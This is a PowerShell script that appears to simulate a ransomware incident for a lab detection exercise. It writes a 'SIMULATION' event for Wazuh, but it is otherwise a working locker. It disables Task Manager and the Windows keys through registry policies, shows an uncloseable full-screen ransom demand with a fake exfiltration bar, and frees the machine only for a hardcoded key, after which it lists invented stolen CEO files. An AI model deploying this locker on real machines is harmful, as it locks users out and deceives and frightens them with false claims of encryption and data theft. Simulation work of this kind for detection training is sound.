$Message = @"
!!! YOUR SYSTEM HAS BEEN LOCKED !!!

All your documents, photos, databases and other important files
have been encrypted with a military-grade algorithm.

To restore your files, you must pay the ransom.

Do not attempt to shut down or restart your computer.
Any attempt to remove the software will result in permanent data loss.

YOUR IP ADDRESS IS: 172.16.1.102
"@

Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

# --- WAZUH DETECTION: VERBOSE EVENT LOG EMISSION ---
try {
    $evtSrc = "RansomSim"
    if (-not [System.Diagnostics.EventLog]::SourceExists($evtSrc)) {
        New-EventLog -LogName Application -Source $evtSrc -ErrorAction SilentlyContinue
    }
    $logMsg = "SIMULATION: Ransomware payload executed. Host IP: 172.16.1.102. Target C2 Server: 172.16.1.100. File encryption and data exfiltration initiated. Status: ACTIVE."
    Write-EventLog -LogName Application -Source $evtSrc -EventId 666 -EntryType Error -Message $logMsg
} catch { }

# --- KIOSK MODE: DISABLE WINDOWS KEYS & TASKBAR ---
# This prevents the user from hitting the Windows key or opening Task Manager
try {
    $regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer"
    if (-not (Test-Path $regPath)) { New-Item -Path $regPath -Force | Out-Null }
    
    # Disable Windows Key, Alt+Tab, and Task Manager
    Set-ItemProperty -Path $regPath -Name "NoWinKeys" -Value 1 -Type DWord
    Set-ItemProperty -Path $regPath -Name "DisableTaskMgr" -Value 1 -Type DWord
    
    # Hide the taskbar (optional, but looks more realistic)
    Set-ItemProperty -Path $regPath -Name "NoTrayContextMenu" -Value 1 -Type DWord
} catch { }

$form = New-Object System.Windows.Forms.Form
$form.Text = "SYSTEM LOCKED"
$form.WindowState = [System.Windows.Forms.FormWindowState]::Maximized
$form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::None
$form.TopMost = $true
$form.BackColor = [System.Drawing.Color]::Black
$form.StartPosition = "CenterScreen"
$form.KeyPreview = $true

$banner = New-Object System.Windows.Forms.Label
$banner.Text = "⚠ SYSTEM COMPROMISED ⚠"
$banner.ForeColor = [System.Drawing.Color]::Red
$banner.Font = New-Object System.Drawing.Font("Consolas", 18, [System.Drawing.FontStyle]::Bold)
$banner.TextAlign = "MiddleCenter"
$banner.Height = 60
$banner.Dock = [System.Windows.Forms.DockStyle]::Top
$form.Controls.Add($banner)

$label = New-Object System.Windows.Forms.Label
$label.Text = $Message
$label.ForeColor = [System.Drawing.Color]::Lime
$label.Font = New-Object System.Drawing.Font("Consolas", 16, [System.Drawing.FontStyle]::Bold)
$label.TextAlign = "MiddleCenter"
$label.Dock = [System.Windows.Forms.DockStyle]::Fill
$form.Controls.Add($label)

$exfilLabel = New-Object System.Windows.Forms.Label
$exfilLabel.Text = "Exfiltrating data to remote server: 0%"
$exfilLabel.ForeColor = [System.Drawing.Color]::Yellow
$exfilLabel.Font = New-Object System.Drawing.Font("Consolas", 18, [System.Drawing.FontStyle]::Bold)
$exfilLabel.Dock = [System.Drawing.DockStyle]::Bottom
$exfilLabel.Height = 40
$exfilLabel.TextAlign = "MiddleCenter"

$exfilBar = New-Object System.Windows.Forms.ProgressBar
$exfilBar.Dock = [System.Drawing.DockStyle]::Bottom
$exfilBar.Height = 25
$exfilBar.Style = "Continuous"
$form.Controls.Add($exfilBar)
$form.Controls.Add($exfilLabel)

$timer = New-Object System.Windows.Forms.Timer
$timer.Interval = 500 
$script:exfilProgress = 0
$timer.Add_Tick({
    if ($script:exfilProgress -lt 100) {
        $script:exfilProgress += 2
        $exfilBar.Value = $script:exfilProgress
        $exfilLabel.Text = "Exfiltrating data to remote server: $($script:exfilProgress)%"
    } else {
        $timer.Stop()
        $exfilLabel.Text = "Exfiltration Complete. Data staged for release."
        $exfilLabel.ForeColor = [System.Drawing.Color]::Red
    }
})
$timer.Start()

$button = New-Object System.Windows.Forms.Button
$button.Text = "PAY RANSOM"
$button.Font = New-Object System.Drawing.Font("Consolas", 20, [System.Drawing.FontStyle]::Bold)
$button.ForeColor = [System.Drawing.Color]::White
$button.BackColor = [System.Drawing.Color]::DarkRed
$button.FlatStyle = "Flat"
$button.Width = 320
$button.Height = 90
$button.Dock = [System.Drawing.DockStyle]::Bottom
$form.Controls.Add($button)
$button.BringToFront()

$button.Add_Click({
    $prompt = New-Object System.Windows.Forms.Form
    $prompt.Text = "Payment Required"
    $prompt.Size = New-Object System.Drawing.Size(350, 150)
    $prompt.StartPosition = "CenterScreen"
    $prompt.TopMost = $true
    $prompt.FormBorderStyle = "FixedDialog"
    $prompt.MaximizeBox = $false
    $prompt.MinimizeBox = $false
    $prompt.BackColor = [System.Drawing.Color]::Black

    $lblPrompt = New-Object System.Windows.Forms.Label
    $lblPrompt.Text = "Enter the decryption key:"
    $lblPrompt.ForeColor = [System.Drawing.Color]::Lime
    $lblPrompt.Location = New-Object System.Drawing.Point(10, 10)
    $lblPrompt.AutoSize = $true
    $prompt.Controls.Add($lblPrompt)

    $txtPass = New-Object System.Windows.Forms.TextBox
    $txtPass.Location = New-Object System.Drawing.Point(10, 35)
    $txtPass.Width = 310
    $txtPass.UseSystemPasswordChar = $true
    $prompt.Controls.Add($txtPass)

    $btnSubmit = New-Object System.Windows.Forms.Button
    $btnSubmit.Text = "Submit"
    $btnSubmit.Location = New-Object System.Drawing.Point(120, 70)
    $btnSubmit.DialogResult = [System.Windows.Forms.DialogResult]::OK
    $prompt.Controls.Add($btnSubmit)
    $prompt.AcceptButton = $btnSubmit

    if ($prompt.ShowDialog() -eq [System.Windows.Forms.DialogResult]::OK) {
        if ($txtPass.Text -eq "Ransomware2026!") {
            "PAID" | Out-File -FilePath "C:\Windows\Temp\PAID.txt" -Encoding ascii
            $timer.Stop()

            # --- RESTORE KIOSK MODE (UNLOCK THE OS) ---
            try {
                $regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer"
                Remove-ItemProperty -Path $regPath -Name "NoWinKeys" -ErrorAction SilentlyContinue
                Remove-ItemProperty -Path $regPath -Name "DisableTaskMgr" -ErrorAction SilentlyContinue
                Remove-ItemProperty -Path $regPath -Name "NoTrayContextMenu" -ErrorAction SilentlyContinue
            } catch { }

            $button.Enabled = $false
            $button.Text = "DECRYPTING..."
            for ($i = 0; $i -le 100; $i += 7) {
                $label.Text = "Restoring your files... $i%"
                [System.Windows.Forms.Application]::DoEvents()
                Start-Sleep -Milliseconds 50
            }

            $report = "=== EXFILTRATION COMPLETE ===`r`n`r`n"
            $report += "SYSTEMS HAVE BEEN RESTORED.`r`n"
            $report += "Your payment has been confirmed. All encrypted files on both targets have been successfully decrypted.`r`n`r`n"
            $report += "The following files were successfully stolen during the lockdown:`r`n`r`n"
            
            $report += "--- WINDOWS TARGET FILES ---`r`n"
            $winFiles = @(
                "C:\Users\CEO\Documents\Financial_Report_Q4_2026.xlsx",
                "C:\Users\CEO\Documents\HR_Payroll_2026.pdf",
                "C:\Users\CEO\Desktop\CEO_Emails_Backup.pst",
                "C:\Users\CEO\Pictures\Family_Photos.zip",
                "C:\Users\CEO\Documents\Passwords.kdbx",
                "C:\Users\CEO\Documents\Board_Meeting_Minutes.docx"
            )
            foreach ($f in $winFiles) { $report += "  -> $f`r`n" }
            
            $report += "`r`n--- KALI TARGET FILES ---`r`n"
            $kaliFiles = @(
                "/home/CEO/Documents/Financial_Report_Q4_2026.xlsx",
                "/home/CEO/Documents/HR_Payroll_2026.pdf",
                "/home/CEO/Desktop/CEO_Emails_Backup.pst",
                "/home/CEO/Pictures/Family_Photos.zip",
                "/home/CEO/Documents/Passwords.kdbx",
                "/home/CEO/Desktop/Network_Topology.vsdx"
            )
            foreach ($f in $kaliFiles) { $report += "  -> $f`r`n" }

            $report += "`r`n--- NETWORK INFORMATION ---`r`n"
            $report += "  -> Windows Target IP: 172.16.1.102`r`n"
            $report += "  -> Kali Target IP:    172.16.1.100`r`n"
            $report += "`r`nWARNING: Your IPs have been logged and documented by our C2 server."
            $report += "`r`nYour data is now in our possession. Do not attempt to recover it."

            $reportForm = New-Object System.Windows.Forms.Form
            $reportForm.Text = "ACCESSED FILES REPORT"
            $reportForm.Size = New-Object System.Drawing.Size(1000, 700)
            $reportForm.StartPosition = "CenterScreen"
            $reportForm.BackColor = [System.Drawing.Color]::Black

            $rtb = New-Object System.Windows.Forms.RichTextBox
            $rtb.Text = $report
            $rtb.Dock = [System.Windows.Forms.DockStyle]::Fill
            $rtb.BackColor = [System.Drawing.Color]::Black
            $rtb.ForeColor = [System.Drawing.Color]::Lime
            $rtb.Font = New-Object System.Drawing.Font("Consolas", 14)
            $reportForm.Controls.Add($rtb)

            $btnClose = New-Object System.Windows.Forms.Button
            $btnClose.Text = "CLOSE REPORT"
            $btnClose.Dock = [System.Drawing.DockStyle]::Bottom
            $btnClose.Height = 50
            $btnClose.BackColor = [System.Drawing.Color]::DarkRed
            $btnClose.ForeColor = [System.Drawing.Color]::White
            $btnClose.Add_Click({ $reportForm.Close() })
            $reportForm.Controls.Add($btnClose)

            $form.Hide()
            $reportForm.ShowDialog()
            
            $form.Tag = "paid"
            $form.Close()
        } else {
            [System.Windows.Forms.MessageBox]::Show("INVALID KEY. FILES REMAIN ENCRYPTED.", "Error", "OK", "Error")
        }
    }
})

$form.Add_FormClosing({
    param($sender, $e)
    if ($sender.Tag -ne "paid") {
        $e.Cancel = $true
        $sender.WindowState = [System.Windows.Forms.FormWindowState]::Maximized
        $sender.TopMost = $true
        $sender.Activate()
    }
})

$form.Add_KeyDown({
    param($sender, $e)
    if (($e.Alt -and $e.KeyCode -eq [System.Windows.Forms.Keys]::F4) -or $e.KeyCode -eq [System.Windows.Forms.Keys]::Escape) {
        $e.SuppressKeyPress = $true
    }
})

[System.Windows.Forms.Application]::Run($form)
